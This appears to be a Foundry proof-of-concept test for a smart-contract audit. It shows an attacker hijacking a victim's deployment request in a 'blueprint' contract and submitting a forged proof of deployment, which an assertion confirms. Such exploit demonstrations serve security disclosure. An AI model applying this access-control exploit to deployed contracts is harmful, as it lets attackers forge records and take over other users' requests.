// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9016_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xCAFE);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(
            projectId, "base64Proposal", "https://server.example"
        );

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, requestID);

        vm.prank(attacker);
        blueprint.submitProofOfDeployment(projectId, requestID, "forged-proof");

        assertEq(blueprint.getDeploymentProof(requestID), "forged-proof", "proof not forged");
    }
}
